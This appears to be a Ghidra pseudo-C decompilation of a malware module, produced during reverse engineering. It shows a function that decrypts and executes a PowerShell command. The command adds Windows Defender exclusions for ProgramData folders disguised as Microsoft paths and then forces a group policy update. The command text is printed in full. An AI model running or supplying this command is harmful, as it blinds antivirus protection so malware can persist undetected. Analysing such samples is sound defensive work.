/*
 * agent/defender.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 3   range: 0x1400179b0 - 0x140017a60
 *
 * decrypted strings in this module:
 *   0x140017a10  "powershell -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\Windows\Microsoft','C:\ProgramData\Microsoft\Windows'" && gpupdate /force"
 */

/* ---- defender_add_exclusions @ 0x1400179b0 ---- */
void defender_add_exclusions(void)

{
  LPCSTR lpString2;
  CHAR local_408 [1032];
  
  lpString2 = (LPCSTR)str_140017a10() /* "powershell -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\Windows\Microsoft','C:\ProgramData\Microsoft\Windows'" && gpupdate /force" */;
  FUN_140040280(local_408,0,0x400);
  lstrcpynA(local_408,lpString2,0x400);
  shell_exec_cmd(local_408);
  return;
}

/* ---- str_140017a10 @ 0x140017a10 ---- */
longlong str_140017a10(void)

{
  FUN_1400a56e0(0x1400a75ef,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x650);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x650;
}

/* ---- FUN_140017a60 @ 0x140017a60 ---- */
undefined8 FUN_140017a60(void)

{
  defender_add_exclusions();
  return 0;
}

